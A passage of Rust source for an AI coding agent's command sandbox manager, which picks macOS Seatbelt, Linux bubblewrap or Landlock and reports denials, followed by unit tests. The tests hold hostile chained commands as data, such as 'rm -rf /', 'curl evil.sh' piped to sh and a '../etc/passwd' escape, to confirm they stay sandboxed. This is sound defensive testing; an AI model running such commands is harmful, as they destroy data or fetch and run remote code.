            sandbox_backend: None,
            sandbox_unavailable_reason: Some(reason.into()),
            sandbox_fallback_allowed: true,
            sandbox_excluded_command: None,
            sandbox_fail_closed: false,
        }
    }

    #[must_use]
    pub fn excluded(policy: &SandboxPolicy, command: impl Into<String>) -> Self {
        Self {
            sandbox_requested: true,
            sandbox_effective: false,
            sandbox_policy: policy.name().to_string(),
            sandbox_backend: None,
            sandbox_unavailable_reason: None,
            sandbox_fallback_allowed: true,
            sandbox_excluded_command: Some(command.into()),
            sandbox_fail_closed: false,
        }
    }

    #[must_use]
    pub fn allows_execution(&self) -> bool {
        self.sandbox_effective || !self.sandbox_fail_closed
    }
}

/// Detect what sandbox technology is available on the current platform.
pub fn get_platform_sandbox() -> Option<SandboxType> {
    #[cfg(target_os = "macos")]
    {
        if seatbelt::is_available() {
            return Some(SandboxType::MacosSeatbelt);
        }
    }

    #[cfg(target_os = "linux")]
    {
        if landlock::is_available() {
            return Some(SandboxType::LinuxLandlock);
        }
    }

    #[cfg(target_os = "windows")]
    {
        if windows::is_available() {
            return Some(SandboxType::Windows);
        }
    }

    None
}

/// Check if sandboxing is available on this platform.
///
/// Must agree with [`SandboxManager::select_sandbox`]'s backend choice: on
/// Linux, bwrap is selected whenever installed (Landlock is only the
/// fallback), so availability detection counts bwrap too — otherwise a
/// bwrap-only host reports "no sandbox" here while selection happily
/// enforces through bwrap, and callers gating on this probe refuse
/// confinement that exists.
pub fn is_sandbox_available() -> bool {
    #[cfg(target_os = "linux")]
    {
        if bwrap::is_available() {
            return true;
        }
    }
    get_platform_sandbox().is_some()
}

/// Manager for sandbox operations.
///
/// The `SandboxManager` is responsible for:
/// - Detecting available sandbox technologies
/// - Transforming `CommandSpecs` into sandboxed `ExecEnvs`
/// - Detecting sandbox denials from command output
#[derive(Debug, Default)]
pub struct SandboxManager {
    /// Cached sandbox availability check.
    sandbox_available: Option<bool>,

    /// Force a specific sandbox type (for testing).
    #[allow(dead_code)]
    forced_sandbox: Option<SandboxType>,

    /// When true and bwrap is available on Linux, route commands through
    /// bubblewrap instead of Landlock alone (#2184).
    prefer_bwrap: bool,
}

impl SandboxManager {
    /// Create a new `SandboxManager`.
    pub fn new() -> Self {
        Self::default()
    }

    /// Create a new `SandboxManager` with bwrap preference (#2184).
    ///
    /// `prefer_bwrap` is deprecated and ignored: bwrap is selected whenever
    /// it is installed (`select_sandbox`).
    pub fn with_bwrap_preference(prefer_bwrap: bool) -> Self {
        Self {
            prefer_bwrap,
            ..Self::default()
        }
    }

    /// Set the bwrap preference (#2184).
    pub fn set_prefer_bwrap(&mut self, prefer: bool) {
        self.prefer_bwrap = prefer;
    }

    /// Test seam: force `select_sandbox` to report no backend, so
    /// platform-independent tests can exercise the unavailable/fail-closed
    /// decision path (`decide_sandbox`) on any host. Public because the
    /// engine crate's shell-manager tests drive it cross-crate.
    pub fn force_no_backend(&mut self) {
        self.forced_sandbox = Some(SandboxType::None);
    }

    /// Check if sandboxing is available.
    pub fn is_available(&mut self) -> bool {
        if let Some(available) = self.sandbox_available {
            return available;
        }

        let available = is_sandbox_available();
        self.sandbox_available = Some(available);
        available
    }

    /// Select the appropriate sandbox type for the given policy.
    pub fn select_sandbox(&self, policy: &SandboxPolicy) -> SandboxType {
        // If the policy doesn't want sandboxing, return None
        if !policy.should_sandbox() {
            return SandboxType::None;
        }

        // Check for forced sandbox (testing)
        if let Some(forced) = self.forced_sandbox {
            return forced;
        }

        // Use platform default. On Linux, bwrap wins whenever installed: its
        // mount-namespace isolation also denies network (Landlock here is
        // filesystem-only) and keeps the protected control-plane subpaths
        // read-only inside writable roots, which Landlock's rule-union
        // semantics cannot express. Landlock (kernel 5.13+) is the enforcing
        // fallback when bwrap is absent.
        #[cfg(target_os = "linux")]
        {
            if self.prefer_bwrap {
                tracing::debug!(
                    "prefer_bwrap is the default behavior: bwrap is selected automatically \
                     whenever installed; the setting is ignored"
                );
            }
            if bwrap::is_available() {
                return SandboxType::LinuxBwrap;
            }
        }
        get_platform_sandbox().unwrap_or(SandboxType::None)
    }

    /// Transform a `CommandSpec` into a sandboxed `ExecEnv`.
    ///
    /// This is the main entry point for sandboxing. It takes a command
    /// specification and returns the actual command to run, which may
    /// include sandbox wrapper commands. Fallible because the Linux
    /// Landlock arm builds its ruleset here (in the parent, before any
    /// fork): a sandbox that cannot be constructed must make the caller
    /// refuse the spawn, not degrade into an unconfined run.
    pub fn prepare(&self, spec: &CommandSpec) -> Result<ExecEnv> {
        let sandbox_type = self.select_sandbox(&spec.sandbox_policy);

        match sandbox_type {
            SandboxType::None => Ok(Self::prepare_unsandboxed(spec)),

            #[cfg(target_os = "macos")]
            SandboxType::MacosSeatbelt => Ok(Self::prepare_seatbelt(spec)),

            #[cfg(target_os = "linux")]
            SandboxType::LinuxLandlock => self.prepare_landlock(spec),

            #[cfg(target_os = "linux")]
            SandboxType::LinuxBwrap => Ok(Self::prepare_bwrap(spec)),

            #[cfg(target_os = "windows")]
            SandboxType::Windows => Ok(Self::prepare_windows(spec)),
        }
    }

    pub fn prepare_unsandboxed_for_fallback(spec: &CommandSpec) -> ExecEnv {
        Self::prepare_unsandboxed(spec)
    }

    /// Prepare an unsandboxed execution environment.
    fn prepare_unsandboxed(spec: &CommandSpec) -> ExecEnv {
        let mut command = vec![spec.program.clone()];
        command.extend(spec.args.clone());

        ExecEnv {
            command,
            cwd: spec.cwd.clone(),
            env: spec.env.clone(),
            timeout: spec.timeout,
            sandbox_type: SandboxType::None,
            policy: spec.sandbox_policy.clone(),
            #[cfg(target_os = "linux")]
            landlock: None,
        }
    }

    /// Prepare a Seatbelt-sandboxed execution environment (macOS).
    #[cfg(target_os = "macos")]
    fn prepare_seatbelt(spec: &CommandSpec) -> ExecEnv {
        // Build the original command
        let mut original_command = vec![spec.program.clone()];
        original_command.extend(spec.args.clone());

        // Generate sandbox-exec arguments
        let seatbelt_args =
            seatbelt::create_seatbelt_args(original_command, &spec.sandbox_policy, &spec.cwd);

        // Prepend sandbox-exec to the command
        let mut command = vec![seatbelt::SANDBOX_EXEC_PATH.to_string()];
        command.extend(seatbelt_args);

        // Add sandbox indicator to environment
        let mut env = spec.env.clone();
        env.insert("DEEPSEEK_SANDBOX".to_string(), "seatbelt".to_string());

        ExecEnv {
            command,
            cwd: spec.cwd.clone(),
            env,
            timeout: spec.timeout,
            sandbox_type: SandboxType::MacosSeatbelt,
            policy: spec.sandbox_policy.clone(),
        }
    }

    /// Prepare a bwrap-sandboxed execution environment (Linux).
    #[cfg(target_os = "linux")]
    fn prepare_bwrap(spec: &CommandSpec) -> ExecEnv {
        let command =
            bwrap::build_bwrap_command(&spec.cwd, &spec.program, &spec.args, &spec.sandbox_policy);

        let mut env = spec.env.clone();
        env.insert("DEEPSEEK_SANDBOX".to_string(), "bwrap".to_string());

        ExecEnv {
            command,
            cwd: spec.cwd.clone(),
            env,
            timeout: spec.timeout,
            sandbox_type: SandboxType::LinuxBwrap,
            policy: spec.sandbox_policy.clone(),
            landlock: None,
        }
    }

    /// Prepare a Landlock-confined execution environment (Linux).
    ///
    /// Builds and fully populates the ruleset in the parent (full-disk
    /// read/execute, `/dev/null`, the policy's writable roots — see
    /// [`landlock::LandlockSandbox::from_policy`]) and carries it on the
    /// [`ExecEnv`]; the spawn sites apply it between fork and exec via
    /// `install_sandbox_preexec`. Failing here makes `prepare` return
    /// `Err`, and the caller must refuse to spawn: a ruleset the kernel
    /// will not accept must not degrade into an unconfined run.
    #[cfg(target_os = "linux")]
    fn prepare_landlock(&self, spec: &CommandSpec) -> Result<ExecEnv> {
        let _ = self;
        let sandbox = landlock::LandlockSandbox::from_policy(&spec.sandbox_policy, &spec.cwd)
            .context(
                "Landlock ruleset construction failed (policy paths rejected by the kernel)",
            )?;

        let mut command = vec![spec.program.clone()];
        command.extend(spec.args.clone());

        let mut env = spec.env.clone();
        env.insert("DEEPSEEK_SANDBOX".to_string(), "landlock".to_string());

        Ok(ExecEnv {
            command,
            cwd: spec.cwd.clone(),
            env,
            timeout: spec.timeout,
            sandbox_type: SandboxType::LinuxLandlock,
            policy: spec.sandbox_policy.clone(),
            landlock: Some(std::sync::Arc::new(sandbox)),
        })
    }

    /// Prepare a Windows execution environment.
    ///
    /// No Windows helper exists (`windows::is_available()` is false, so this
    /// arm is unreachable from platform detection). If it is ever reached
    /// via a forced sandbox type, report `SandboxType::None`: without a Job
    /// Object / AppContainer helper there is no containment to advertise.
    #[cfg(target_os = "windows")]
    fn prepare_windows(spec: &CommandSpec) -> ExecEnv {
        Self::prepare_unsandboxed(spec)
    }

    /// Check if a command failure was due to sandbox denial.
    ///
    /// This helps distinguish between legitimate command failures and
    /// sandbox-blocked operations.
    pub fn was_denied(sandbox_type: SandboxType, exit_code: i32, stderr: &str) -> bool {
        #[cfg(not(any(target_os = "macos", target_os = "linux")))]
        let _ = (exit_code, stderr);

        match sandbox_type {
            SandboxType::None => false,

            #[cfg(target_os = "macos")]
            SandboxType::MacosSeatbelt => seatbelt::detect_denial(exit_code, stderr),

            #[cfg(target_os = "linux")]
            SandboxType::LinuxLandlock | SandboxType::LinuxBwrap => {
                landlock::detect_denial(exit_code, stderr)
            }

            #[cfg(target_os = "windows")]
            SandboxType::Windows => windows::detect_denial(exit_code, stderr),
        }
    }

    /// Get a human-readable description of why a command was blocked.
    pub fn denial_message(sandbox_type: SandboxType, stderr: &str) -> String {
        #[cfg(not(any(target_os = "macos", target_os = "linux")))]
        let _ = stderr;

        match sandbox_type {
            SandboxType::None => "Command failed (no sandbox)".to_string(),

            #[cfg(target_os = "macos")]
            SandboxType::MacosSeatbelt => {
                if stderr.contains("file-write") {
                    "Sandbox blocked write access. The command tried to write to a protected location.".to_string()
                } else if stderr.contains("network") {
                    "Sandbox blocked network access. Enable network_access in sandbox policy if needed.".to_string()
                } else {
                    format!(
                        "Sandbox blocked operation: {}",
                        stderr.lines().next().unwrap_or("unknown")
                    )
                }
            }

            #[cfg(target_os = "linux")]
            SandboxType::LinuxLandlock | SandboxType::LinuxBwrap => {
                // Seccomp patterns checked first because they are more specific (#2182).
                if stderr.contains("Bad system call")
                    || stderr.contains("bad system call")
                    || stderr.contains("SIGSYS")
                    || stderr.contains("seccomp")
                {
                    "Seccomp blocked a disallowed system call (e.g., ptrace, mount, kexec)."
                        .to_string()
                } else if stderr.contains("Permission denied") {
                    "Landlock blocked access. The command tried to access a restricted path."
                        .to_string()
                } else {
                    format!(
                        "Landlock blocked operation: {}",
                        stderr.lines().next().unwrap_or("unknown")
                    )
                }
            }

            #[cfg(target_os = "windows")]
            SandboxType::Windows => {
                if stderr.contains("Access is denied") {
                    "Windows sandbox blocked access. The command lacked required privileges."
                        .to_string()
                } else if stderr.contains("network") {
                    "Windows sandbox blocked network access. Enable network_access in policy if needed."
                        .to_string()
                } else {
                    format!(
                        "Windows sandbox blocked operation: {}",
                        stderr.lines().next().unwrap_or("unknown")
                    )
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;
    use std::path::PathBuf;
    use std::time::Duration;

    /// The approval gate reads the same control plane at any depth and
    /// leaves ordinary project content alone.
    #[test]
    fn agent_control_plane_is_read_at_any_depth() {
        for relative in [
            "AGENTS.md",
            "docs/CLAUDE.md",
            ".claude/skills/release/SKILL.md",
            ".codesmith/config.toml",
            ".agents/skills/release",
            ".git/hooks/pre-commit",
            ".git/config",
            // Every spelling of a control-plane name: `agents.md` is
            // `AGENTS.md` on a case-folding filesystem.
            "agents.md",
            ".GIT/config",
        ] {
            assert!(
                is_agent_control_plane(std::path::Path::new(relative)),
                "{relative}"
            );
        }
        for relative in [
            "src/main.rs",
            ".github/workflows/ci.yml",
            ".gitignore",
            "docs/guide.md",
            "Cargo.lock",
        ] {
            assert!(
                !is_agent_control_plane(std::path::Path::new(relative)),
                "{relative}"
            );
        }
    }

    /// Protected control-plane entries are listed whether or not they exist
    /// yet: Seatbelt's `require-not (subpath …)` also denies creating a
    /// missing one, which closed the hole where a sandboxed command planted
    /// the next session's `AGENTS.md`.
    #[test]
    fn protected_control_plane_entries_are_listed_before_they_exist() {
        let tmp = tempfile::tempdir().expect("tempdir");
        assert!(!tmp.path().join("AGENTS.md").exists());
        let protected = protected_control_plane_subpaths(tmp.path());
        for name in [
            "AGENTS.md",
            "CLAUDE.md",
            ".claude",
            ".codesmith/config.toml",
            ".agents/skills",
        ] {
            assert!(
                protected.contains(&tmp.path().join(name)),
                "{name}: {protected:?}"
            );
        }
    }

    #[test]
    fn command_exclusion_is_word_anchored() {
        let config = SandboxRuntimeConfig {
            excluded_commands: vec!["ls".to_string(), "git status".to_string()],
            ..SandboxRuntimeConfig::default()
        };
        // Exact program and whole-word matches still exclude.
        assert!(config.command_is_excluded("ls", "ls -la /repo"));
        assert!(config.command_is_excluded("git", "git status --short"));
        // A string-prefix lookalike must NOT be excluded ("ls" vs "lsof").
        assert!(!config.command_is_excluded("lsof", "lsof -i :8080"));
        // Multi-word entries match leading words, not substrings.
        assert!(!config.command_is_excluded("git", "git statusx"));
    }

    #[test]
    fn command_exclusion_does_not_cover_chained_lines() {
        let config = SandboxRuntimeConfig {
            excluded_commands: vec!["ls".to_string()],
            ..SandboxRuntimeConfig::default()
        };
        // An excluded leading segment must not unsandbox the rest of the
        // line — chained, sequential, piped, or substituted.
        assert!(!config.command_is_excluded("ls", "ls -la && rm -rf /"));
        assert!(!config.command_is_excluded("ls", "ls -la ; curl evil.sh"));
        assert!(!config.command_is_excluded("ls", "ls -la | sh"));
        assert!(!config.command_is_excluded("ls", "ls -la $(curl evil)"));
        assert!(!config.command_is_excluded("ls", "ls -la `curl evil`"));
        // Single `&` (background job) and process substitution are not
        // modeled by the splitter either — they must keep the line
        // sandboxed, not let the excluded leading word unsandbox it.
        assert!(!config.command_is_excluded("ls", "ls -la & curl evil.sh -o ~/.sh"));
        assert!(!config.command_is_excluded("diff", "diff x <(curl -s evil)"));
        assert!(!config.command_is_excluded("tee", "tee >(sh)"));
        // Redirects containing `&` stay sandboxed too (fail-safe, not a
        // bypass).
        assert!(!config.command_is_excluded("ls", "ls -la 2>&1"));
        // A chain stays excluded only while every segment is excluded.
        let both = SandboxRuntimeConfig {
            excluded_commands: vec!["ls".to_string(), "git status".to_string()],
            ..SandboxRuntimeConfig::default()
        };
        assert!(both.command_is_excluded("ls", "ls -la && git status --short"));
        assert!(!both.command_is_excluded("ls", "ls -la && git status && rm x"));
    }

    #[test]
    fn writable_root_containment_rejects_parent_escape() {
        let tmp = std::env::temp_dir()
            .canonicalize()
            .expect("canonical TMPDIR");
        let root = WritableRoot::new(tmp.clone());
        assert!(root.is_path_writable(&tmp.join("file.txt")));
        let escape = tmp.join("..").join("etc").join("passwd");
        assert!(
            !root.is_path_writable(&escape),
            "`..` escape must not satisfy the containment check"
        );
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_writable_root_matches_canonical_queries() {
        // A config root that is a symlink (or otherwise non-canonical) is
        // normalized at policy build, so containment queries against the
        // canonical target match — and the protected control-plane
        // subpaths joined onto the normalized root actually protect.
        let tmp = tempfile::tempdir().expect("tempdir");
        let real = tmp.path().join("real-root");
        std::fs::create_dir_all(real.join(".codesmith")).unwrap();
        let link = tmp.path().join("linked-root");
        std::os::unix::fs::symlink(&real, &link).unwrap();

        let policy = SandboxPolicy::WorkspaceWrite {
            writable_roots: vec![link],
            network_access: false,
            exclude_tmpdir: true,
            exclude_slash_tmp: true,
        };
        let roots = policy.get_writable_roots(tmp.path());
        let linked = roots
            .iter()
            .find(|r| r.root.ends_with("real-root"))
            .expect("symlinked root normalized to its canonical target");
        // A canonical query under the real target is contained...
        assert!(linked.is_path_writable(&real.join("src").join("main.rs")));
        // ...and the control-plane subpath is read-only, not fail-open.
        assert!(
            !linked.is_path_writable(&real.join(".codesmith").join("config.toml")),
            "protected subpath under a symlinked root must stay read-only"
        );
    }

    #[test]
    fn workspace_write_excludes_temp_dirs_by_default() {
        let policy = SandboxPolicy::default();
        let SandboxPolicy::WorkspaceWrite {
            exclude_tmpdir,
            exclude_slash_tmp,
            ..
        } = policy
        else {
            panic!("default policy must be workspace-write");
        };
        assert!(exclude_tmpdir, "TMPDIR must be excluded by default");
        assert!(exclude_slash_tmp, "/tmp must be excluded by default");

        let canonical_tmp = Path::new("/tmp").canonicalize().unwrap_or_default();
        let roots = policy.get_writable_roots(Path::new("/nonexistent-cwd"));
        assert!(!roots.iter().any(|r| r.root == canonical_tmp));

        // Explicit opt-in still adds them back.
        let opted_in = SandboxPolicy::WorkspaceWrite {
            writable_roots: vec![],
            network_access: false,
            exclude_tmpdir: false,
            exclude_slash_tmp: false,
        };
        let roots = opted_in.get_writable_roots(Path::new("/nonexistent-cwd"));
        assert!(roots.iter().any(|r| r.root == canonical_tmp));
    }

    #[test]
    fn test_command_spec_shell() {
        let spec = CommandSpec::shell("echo hello", PathBuf::from("/tmp"), Duration::from_secs(30));

        // Program and args depend on the detected shell.
        assert!(!spec.program.is_empty(), "program must not be empty");
        assert!(!spec.args.is_empty(), "args must not be empty");
        assert_eq!(spec.display_command(), "echo hello");
    }

    #[test]
    fn test_command_spec_shell_custom_posix_path_display() {
        let spec = CommandSpec {
            program: "/bin/zsh".to_string(),
            args: vec!["-c".to_string(), "echo hello".to_string()],
            cwd: PathBuf::from("/tmp"),
            env: HashMap::new(),
            timeout: Duration::from_secs(30),
            sandbox_policy: SandboxPolicy::default(),
            justification: None,
        };

        assert_eq!(spec.display_command(), "echo hello");
    }

    #[test]
    fn test_command_spec_shell_quoted_arg_not_split() {
        // Regression for #1691: a `-m` message containing spaces must remain a
        // single, unsplit argv entry. The shell command string is passed
        // verbatim as ONE argument (`sh -c <cmd>` / `cmd /C <payload>`); we
        // must never tokenize it ourselves into `feat:` / `complete` /
        // `sub-pages"`.
        let cmd = r#"git commit -m "feat: complete sub-pages""#;
        let spec = CommandSpec::shell(cmd, PathBuf::from("/tmp"), Duration::from_secs(30));

        let dispatcher = crate::shell_dispatcher::global_dispatcher();
        assert_eq!(spec.program, dispatcher.kind().binary());
        if dispatcher.kind().is_powershell() {
            assert_eq!(
                spec.args,
                vec![
                    dispatcher.kind().command_flag().to_string(),
                    "-Command".to_string(),
                    format!("[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; {cmd}")
                ]
            );
        } else {
            let expected = if matches!(dispatcher.kind(), crate::shell_dispatcher::ShellKind::Cmd) {
                vec!["/C".to_string(), format!("chcp 65001 >NUL & {cmd}")]
            } else {
                vec![
                    dispatcher.kind().command_flag().to_string(),
                    cmd.to_string(),
                ]
            };
            assert_eq!(spec.args, expected);
            // The quoted message is intact in a single argv slot — shell `-c`
            // performs POSIX tokenization, yielding the correct argv:
            // ["git","commit","-m","feat: complete sub-pages"].
            assert_eq!(spec.args.len(), 2);
            assert!(spec.args[1].contains(r#""feat: complete sub-pages""#));
        }
        assert_eq!(spec.display_command(), cmd);
    }

    #[test]
    fn test_command_spec_program() {
        let spec = CommandSpec::program(
            "cargo",
            vec!["build".to_string(), "--release".to_string()],
            PathBuf::from("/project"),
            Duration::from_secs(300),
        );

        assert_eq!(spec.program, "cargo");
        assert_eq!(spec.display_command(), "cargo build --release");
    }

    #[test]
    fn test_command_spec_builder() {
        let spec = CommandSpec::shell("test", PathBuf::from("."), Duration::from_secs(10))
            .with_policy(SandboxPolicy::ReadOnly)
            .with_env_var("FOO", "bar")
            .with_justification("Testing");

        assert!(matches!(spec.sandbox_policy, SandboxPolicy::ReadOnly));
        assert_eq!(spec.env.get("FOO"), Some(&"bar".to_string()));
        assert_eq!(spec.justification, Some("Testing".to_string()));
    }

    #[test]
    fn test_sandbox_manager_new() {
        let manager = SandboxManager::new();
        assert!(manager.sandbox_available.is_none());
    }

    #[test]
    fn test_sandbox_manager_select_sandbox() {
        let manager = SandboxManager::new();

        // DangerFullAccess should never sandbox
        let no_sandbox = manager.select_sandbox(&SandboxPolicy::DangerFullAccess);
        assert_eq!(no_sandbox, SandboxType::None);

        // ExternalSandbox should never sandbox
        let external = manager.select_sandbox(&SandboxPolicy::ExternalSandbox {
            network_access: true,
        });
        assert_eq!(external, SandboxType::None);
    }

    #[test]
    fn test_prepare_unsandboxed() {
        let manager = SandboxManager::new();
        let spec = CommandSpec::shell("echo test", PathBuf::from("/tmp"), Duration::from_secs(30))
            .with_policy(SandboxPolicy::DangerFullAccess);

        let env = manager.prepare(&spec).expect("prepare");
        let dispatcher = crate::shell_dispatcher::global_dispatcher();

        assert_eq!(env.sandbox_type, SandboxType::None);
        if dispatcher.kind().is_powershell() {
            assert_eq!(
                env.command,
                vec![
                    dispatcher.kind().binary().to_string(),
                    dispatcher.kind().command_flag().to_string(),
                    "-Command".to_string(),
                    "[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; echo test"
                        .to_string(),
                ]
            );
        } else if matches!(dispatcher.kind(), crate::shell_dispatcher::ShellKind::Cmd) {
            assert_eq!(
                env.command,
                vec![
                    dispatcher.kind().binary().to_string(),
                    "/C".to_string(),
                    "chcp 65001 >NUL & echo test".to_string(),
                ]
            );
        } else {
            assert_eq!(
                env.command,
                vec![
                    dispatcher.kind().binary().to_string(),
                    dispatcher.kind().command_flag().to_string(),
                    "echo test".to_string(),
                ]
            );
        }
        assert!(!env.is_sandboxed());
    }

    #[test]
    fn test_exec_env_helpers() {
        let env = ExecEnv {
            command: vec![
                "sandbox-exec".to_string(),
                "-p".to_string(),
                "policy".to_string(),
                "--".to_string(),
                "echo".to_string(),
                "hello".to_string(),
            ],
            cwd: PathBuf::from("/tmp"),
            env: HashMap::new(),
            timeout: Duration::from_secs(30),
            sandbox_type: SandboxType::None,
            policy: SandboxPolicy::default(),
            #[cfg(target_os = "linux")]
            landlock: None,
        };

        assert_eq!(env.program(), "sandbox-exec");
        assert_eq!(env.args().len(), 5);
    }

    #[test]
    fn test_sandbox_type_display() {
        assert_eq!(format!("{}", SandboxType::None), "none");

        #[cfg(target_os = "macos")]
        assert_eq!(format!("{}", SandboxType::MacosSeatbelt), "macos-seatbelt");
    }

    // ── Parity tests (#2187) ──────────────────────────────────────────────

    /// The direction that holds on every host. The reverse does not: a
    /// bwrap-only Linux host reports no platform backend yet is available
    /// (`is_sandbox_available`).
    #[test]
    fn sandbox_available_whenever_a_platform_backend_is_reported() {
        if let Some(backend) = get_platform_sandbox() {
            assert!(
                is_sandbox_available(),
                "{backend:?} is reported, so a sandbox must be available"
            );
        }
    }

    #[test]
    #[cfg(target_os = "macos")]
    fn test_parity_macos_seatbelt_available() {
        let st = get_platform_sandbox();
        assert!(matches!(st, Some(SandboxType::MacosSeatbelt)));
    }

    /// `get_platform_sandbox` consults Landlock alone, so it reports a
    /// backend exactly when Landlock detection does — and never bwrap, which
    /// only `select_sandbox` picks. A kernel without Landlock and broken
    /// detection look alike here; `landlock`'s own tests tell them apart.
    #[test]
    #[cfg(target_os = "linux")]
    fn linux_platform_sandbox_tracks_landlock_detection() {
        let st = get_platform_sandbox();
        assert_eq!(st.is_some(), landlock::is_available());
        if landlock::is_available() {
            assert_eq!(st, Some(SandboxType::LinuxLandlock));
        }
    }

    /// A command that exited 0 is never a sandbox denial, even when its
    /// stderr reads like one. Each case pairs denial-shaped stderr with exit
    /// code 0; the control beside it shows the same text at a non-zero exit
    /// is a denial, so it is the exit code that flips the answer.
    #[test]
    fn test_parity_denial_zero_exit_never_denied() {
        // Reads as a denial to the Seatbelt and Landlock detectors.
        const DENIAL_TEXT: &str = "Operation not permitted";

        // No sandbox, no denial — at any exit code.
        assert!(!SandboxManager::was_denied(
            SandboxType::None,
            1,
            DENIAL_TEXT
        ));

        #[cfg(target_os = "macos")]
        {
            assert!(SandboxManager::was_denied(
                SandboxType::MacosSeatbelt,
                1,
                DENIAL_TEXT
            ));
            assert!(!SandboxManager::was_denied(
                SandboxType::MacosSeatbelt,
                0,
                DENIAL_TEXT
            ));
        }
        #[cfg(target_os = "linux")]
        {
            for backend in [SandboxType::LinuxLandlock, SandboxType::LinuxBwrap] {
                assert!(SandboxManager::was_denied(backend, 1, DENIAL_TEXT));
                assert!(!SandboxManager::was_denied(backend, 0, DENIAL_TEXT));
            }
        }
        #[cfg(target_os = "windows")]
        {
            const DENIED: &str = "Access is denied";
            assert!(SandboxManager::was_denied(SandboxType::Windows, 1, DENIED));
            assert!(!SandboxManager::was_denied(SandboxType::Windows, 0, DENIED));
        }
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn test_parity_seccomp_sigsys_detected() {
        assert!(SandboxManager::was_denied(
            SandboxType::LinuxLandlock,
            31,
            ""
        ));
        assert!(SandboxManager::was_denied(
            SandboxType::LinuxLandlock,
            1,
            "Bad system call"
        ));
    }

    #[test]
    #[cfg(target_os = "macos")]
    fn test_parity_seatbelt_file_write_detected() {
        // Seatbelt patterns use "Sandbox: <cmd> denied <operation>" format.
        assert!(SandboxManager::was_denied(
            SandboxType::MacosSeatbelt,
            1,
            "Sandbox: ls denied file-write*"
        ));
        assert!(SandboxManager::was_denied(
            SandboxType::MacosSeatbelt,
            1,
            "Operation not permitted"
        ));
    }

    /// `prefer_bwrap` is deprecated and ignored: it must not change the
    /// backend a policy gets, on any host.
    #[test]
    fn bwrap_preference_does_not_change_the_selected_backend() {
        let policy = SandboxPolicy::default();
        let selected = SandboxManager::default().select_sandbox(&policy);
        for prefer in [true, false] {
            assert_eq!(
                SandboxManager::with_bwrap_preference(prefer).select_sandbox(&policy),
                selected,
                "prefer_bwrap = {prefer} must not change the backend"
            );
        }
        let mut manager = SandboxManager::default();
        manager.set_prefer_bwrap(true);
        assert_eq!(manager.select_sandbox(&policy), selected);
    }

    /// bwrap is selected whenever it is installed — whatever the deprecated
    /// preference says. "Installed" is read from the disk, not from the
    /// detection under test: a detector answering `false` on a host that has
    /// bubblewrap would otherwise agree with the selection it broke, and the
    /// host would silently fall back to Landlock (no network denial). Without
    /// bubblewrap the backend is Landlock on a Landlock kernel, none on a
    /// kernel without it.
    #[test]
    #[cfg(target_os = "linux")]
    fn bwrap_is_selected_whenever_installed_whatever_the_preference() {
        let installed = std::path::Path::new(bwrap::BWRAP_PATH).exists();
        let expected = if installed {
            (SandboxType::LinuxBwrap, Some("bwrap"))
        } else if landlock::is_available() {
            (SandboxType::LinuxLandlock, Some("landlock"))
        } else {
            (SandboxType::None, None)
        };
        for manager in [
            SandboxManager::default(),
            SandboxManager::with_bwrap_preference(true),
        ] {
            let spec = CommandSpec::shell("true", PathBuf::from("/tmp"), Duration::from_secs(5))
                .with_policy(SandboxPolicy::default());
            let env = manager.prepare(&spec).expect("prepare");
            assert_eq!(
                (
                    env.sandbox_type,
                    env.env.get("DEEPSEEK_SANDBOX").map(String::as_str)
                ),
                expected
            );
        }
    }

    #[test]
    fn test_parity_exec_env_for_all_policies() {
        let manager = SandboxManager::new();
        let policies = [
            SandboxPolicy::DangerFullAccess,
            SandboxPolicy::ReadOnly,
            SandboxPolicy::workspace_with_network(),
            SandboxPolicy::default(),
        ];
        for policy in &policies {
            let spec = CommandSpec::shell("true", PathBuf::from("/tmp"), Duration::from_secs(5))
                .with_policy(policy.clone());
            let env = manager.prepare(&spec).expect("prepare");
            assert_eq!(env.policy, *policy);
        }
    }

    #[test]
    fn test_strict_widening_lattice() {
        use SandboxPolicy as P;
        let ro = P::ReadOnly;
        let ww = P::default(); // workspace-write, no roots/network, tmp excluded
        let dfa = P::DangerFullAccess;
        let esa = P::ExternalSandbox {
            network_access: true,
        };

        // The escalation ladder: read-only < workspace-write < full access.
        assert!(ww.is_strict_widening_of(&ro));
        assert!(dfa.is_strict_widening_of(&ro));
        assert!(dfa.is_strict_widening_of(&ww));
        // Never an "escalation" to the same or a narrower policy.
        assert!(!ro.is_strict_widening_of(&ro));
        assert!(!ww.is_strict_widening_of(&ww));
        assert!(!dfa.is_strict_widening_of(&dfa));
        assert!(!ro.is_strict_widening_of(&ww));
        assert!(!ww.is_strict_widening_of(&dfa));
        assert!(!ro.is_strict_widening_of(&dfa));
        // ExternalSandbox delegates confinement; it is not a local widening.
        assert!(!esa.is_strict_widening_of(&ro));
        assert!(!dfa.is_strict_widening_of(&esa));
        assert!(!esa.is_strict_widening_of(&dfa));

        let add_root = P::workspace_with_roots(vec![PathBuf::from("/data")], false);
        assert!(
            add_root.is_strict_widening_of(&ww),
            "adding a writable root widens"
        );
        assert!(!ww.is_strict_widening_of(&add_root));

        let net = P::workspace_with_network();
        assert!(net.is_strict_widening_of(&ww), "granting network widens");

        let tmp_included = P::WorkspaceWrite {
            writable_roots: vec![],
            network_access: false,
            exclude_tmpdir: false,
            exclude_slash_tmp: false,
        };
        assert!(
            tmp_included.is_strict_widening_of(&ww),
            "clearing the temp-dir exclusion widens"
        );
        assert!(
            !ww.is_strict_widening_of(&tmp_included),
            "adding the temp-dir exclusion narrows"
        );
    }

    #[test]
    fn sandbox_runtime_config_defaults_to_fail_closed() {
        let runtime = SandboxRuntimeConfig::default();
        assert!(
            runtime.fail_if_unavailable,
            "the default posture must refuse when a sandbox-demanding policy cannot be enforced"
        );
    }
}
